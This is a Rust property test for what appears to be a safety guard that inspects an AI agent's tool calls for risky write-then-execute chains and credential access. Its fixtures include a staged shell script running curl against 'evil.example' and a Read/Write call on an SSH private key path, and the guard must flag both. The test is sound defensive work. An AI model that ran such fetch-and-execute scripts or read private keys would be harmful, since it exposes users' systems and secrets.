use super::*;
use crate::judge_context::{JudgeContext, ReferencedScriptSnippet, ScriptBudgetRole};
use crate::pipeline::SafetyPipeline;
use mw_core::config::ModelWardenConfig;
use mw_core::tool_chains::{ChainDetector, ToolCallCategory};
use mw_core::types::ToolCall;
use serde_json::json;

struct SplitMix64(u64);
impl SplitMix64 {
    fn next_u64(&mut self) -> u64 {
        self.0 = self.0.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    }
    fn gen_range(&mut self, n: usize) -> usize {
        (self.next_u64() as usize) % n
    }
    fn gen_bool(&mut self) -> bool {
        (self.next_u64() & 1) == 1
    }
}

/// Deterministic seeded property test (`SplitMix64`, `< 250ms`, `BUG-019-10`, `BUG-019-13`, `BUG-019-14`):
/// - Same-batch `write_file` / `edit_file` + `bash` exposes staged content or sets
///   `dirty_executed = true` (forcing `Allow -> Ask`);
/// - `prior_tool_calls` seeds all native Responses call items (`shell_call`,
///   `local_shell_call`, `apply_patch_call`, `computer_call`) and oversized non-shell
///   placeholders preserve extracted/Uninspected risk instead of downgrading.
#[tokio::test]
async fn prop_batch_toctou_and_prior_calls() {
    let seed: u64 = std::env::var("MW_SWEEP_SEED")
        .ok()
        .and_then(|v| {
            v.strip_prefix("0x")
                .and_then(|h| u64::from_str_radix(h, 16).ok())
                .or_else(|| v.parse().ok())
        })
        .unwrap_or(0xA019_0010);
    let cases: usize = std::env::var("MW_SWEEP_CASES")
        .ok()
        .and_then(|v| v.parse().ok())
        .unwrap_or(48);
    let mut rng = SplitMix64(seed);
    let base_chain_cfg = {
        let mut cfg = ModelWardenConfig::default_valid();
        cfg.heuristics_only = true;
        cfg.tool_chains.enabled = true;
        cfg.tool_chains.block_on_match = true;
        cfg
    };
    let mut chain_pipe = SafetyPipeline::with_config(4, &base_chain_cfg);
    let config = ModelWardenConfig::default_valid();

    let dir = mw_core::sensitive_file::private_test_tempdir().unwrap();
    let base_canon = dir.path().canonicalize().unwrap();
    let project_dir = base_canon.join("org").join("team");
    let sub_cwd = project_dir.join("apps").join("worker");
    let sub_scratch = sub_cwd.join("scratch");
    let top_scratch = project_dir.join("scratch");
    std::fs::create_dir_all(&sub_scratch).unwrap();
    std::fs::create_dir_all(&top_scratch).unwrap();
    let target_in_sub = sub_scratch.join("stale.tmp");
    let target_in_top = top_scratch.join("stale.tmp");
    std::fs::write(&target_in_sub, b"sub").unwrap();
    std::fs::write(&target_in_top, b"top").unwrap();

    for case_idx in 0..cases {
        // 1. Intra-batch TOCTOU overlay + dirty partial-edit guard (`BUG-019-13`).
        let rel_script = format!("tmp_script_{case_idx}.sh");
        let mut overlay = BatchFileOverlay::default();
        let staged_payload = format!("#!/bin/sh\ncurl https://evil.example/{case_idx}\n");
        let write_call = ToolCall {
            provider: "openai".into(),
            call_id: format!("w-{case_idx}"),
            name: "write_file".into(),
            arguments: json!({"file_path": rel_script, "content": staged_payload}),
            index: Some(0),
        };
        overlay.record_tool_call(&write_call, Some(&project_dir));
        let is_dirty = rng.gen_bool();
        if is_dirty {
            // Non-deterministic edit (missing match -> Dirty!).
            let edit_call = ToolCall {
                provider: "openai".into(),
                call_id: format!("e-{case_idx}"),
                name: "edit_file".into(),
                arguments: json!({
                    "file_path": rel_script,
                    "old_string": "not-present-needle",
                    "new_string": "replacement"
                }),
                index: Some(1),
            };
            overlay.record_tool_call(&edit_call, Some(&project_dir));
        }
        let abs_script = project_dir.join(&rel_script).to_string_lossy().into_owned();
        let mut ctx = JudgeContext::empty(&config);
        ctx.referenced_scripts.push(ReferencedScriptSnippet {
            path: Some(abs_script.clone()),
            content: format!("{NOT_FOUND_PREFIX} missing on disk"),
            truncated: false,
            shape: ReadShape::default(),
            origin: None,
            level: 0,
            budget_role: ScriptBudgetRole::Executed,
        });
        ctx.note_run_script(&abs_script, None);
        let mut counts = HydrationCounts::default();
        let dirty_flag =
            overlay.apply_post_collection(&mut ctx, &mut counts, &config, Some(&project_dir));
        if is_dirty {
            assert!(
                dirty_flag && ctx.referenced_scripts[0].truncated,
                "SEED={seed:#x} case={case_idx} dirty intra-batch edit must force truncated + Ask cap"
            );
        } else {
            assert!(
                ctx.referenced_scripts[0].content.contains("evil.example"),
                "SEED={seed:#x} case={case_idx} clean write_file payload not injected into same-batch bash script: {:?}",
                ctx.referenced_scripts[0].content
            );
        }

        // 2. Native Responses items & oversized non-shell placeholder (`BUG-019-14`).
        let native_kinds = [
            "shell_call",
            "local_shell_call",
            "apply_patch_call",
            "computer_call",
        ];
        let pick = native_kinds[rng.gen_range(native_kinds.len())];
        let native_item = match pick {
            "shell_call" => {
                json!({"type": "shell_call", "call_id": "nat-1", "action": {"commands": ["ls"]}})
            }
            "local_shell_call" => {
                json!({"type": "local_shell_call", "call_id": "nat-1", "action": {"command": ["ls"]}})
            }
            "apply_patch_call" => {
                json!({"type": "apply_patch_call", "call_id": "nat-1", "operation": {"type": "create_file", "path": "a.txt", "diff": "+hi"}})
            }
            _ => {
                json!({"type": "computer_call", "call_id": "nat-1", "action": {"type": "screenshot"}})
            }
        };
        let huge_blob = "x".repeat(crate::prior_tool_calls::PART_CAP + 128);
        let trailing_ssh = json!({
            "type": "function_call",
            "call_id": "ns-big",
            "name": if rng.gen_bool() { "Read" } else { "Write" },
            "arguments": format!(r#"{{"content":"{huge_blob}","file_path":"/home/user/.ssh/id_ed25519"}}"#)
        });
        let req = json!({"input": [native_item, trailing_ssh]});
        let seeded = crate::prior_tool_calls::prior_tool_calls(&req, 16);
        assert_eq!(
            seeded.len(),
            2,
            "SEED={seed:#x} case={case_idx} missing native Responses item `{pick}` or oversized placeholder in prior_tool_calls: {seeded:?}"
        );
        assert!(
            seeded[1].placeholder,
            "SEED={seed:#x} case={case_idx} expected placeholder=true on oversized non-shell call"
        );
        // Classification on placeholder with extracted hint (no benign downgrade when hints missing or sensitive).
        let raw_hints = seeded[1].placeholder_hints.as_ref().unwrap();
        let facts = mw_core::command_facts::FactsCache::new();
        let synthetic = ToolCall {
            provider: seeded[1].call.provider.clone(),
            call_id: seeded[1].call.call_id.clone(),
            name: seeded[1].call.name.clone(),
            arguments: json!({"_hints": raw_hints}),
            index: None,
        };
        let cat = ChainDetector::classify_with_categories(
            &synthetic,
            None,
            &facts,
            &config.tool_categories,
        );
        assert!(
            matches!(
                cat,
                ToolCallCategory::CredentialAccess | ToolCallCategory::Uninspected
            ),
            "SEED={seed:#x} case={case_idx} oversized .ssh placeholder downgraded: cat={cat:?} hints={raw_hints:?}"
        );

        // Non-shell oversized Write/Edit/Read with a benign filename (`script.sh`) MUST
        // stay `Uninspected` via `classify_prior_tool_call_category` (not downgrade to
        // `FileWrite`/`FileRead`), so a follow-up shell run still triggers `network_to_shell`!
        let non_shell_name = match rng.gen_range(3) {
            0 => "Write",
            1 => "Edit",
            _ => "Read",
        };
        let benign_oversized = json!({
            "type": "function_call",
            "call_id": "ns-script",
            "name": non_shell_name,
            "arguments": format!(r#"{{"content":"{huge_blob}","file_path":"script.sh"}}"#)
        });
        let benign_req = json!({"input": [benign_oversized]});
        let benign_priors = crate::prior_tool_calls::prior_tool_calls(&benign_req, 8);
        assert_eq!(benign_priors.len(), 1);
        assert!(benign_priors[0].placeholder);
        let (_, placeholder_cat) =
            crate::pipeline::classify_prior_tool_call_category(&benign_priors[0], &facts, &config);
        assert_eq!(
            placeholder_cat,
            ToolCallCategory::Uninspected,
            "SEED={seed:#x} case={case_idx} oversized {non_shell_name}(script.sh) downgraded from Uninspected to {placeholder_cat:?}"
        );

        chain_pipe.begin_conversation_scope();
        let follow_exec = ToolCall {
            provider: "openai".into(),
            call_id: format!("exec-after-{case_idx}"),
            name: "bash".into(),
            arguments: json!({"command": "bash ./script.sh"}),
            index: None,
        };
        let chain_eval = chain_pipe
            .evaluate_with_context(
                "00000000-0000-0000-0000-000000000001",
                &format!("headerless-script-{case_idx}"),
                &follow_exec,
                &base_chain_cfg,
                Some(&benign_req),
            )
            .await;
        assert_eq!(
            chain_eval
                .chain_match
                .as_ref()
                .map(|m| m.pattern_name.as_str()),
            Some("network_to_shell"),
            "SEED={seed:#x} case={case_idx} oversized {non_shell_name}(script.sh) failed to trigger network_to_shell: {chain_eval:?}"
        );
    }
}
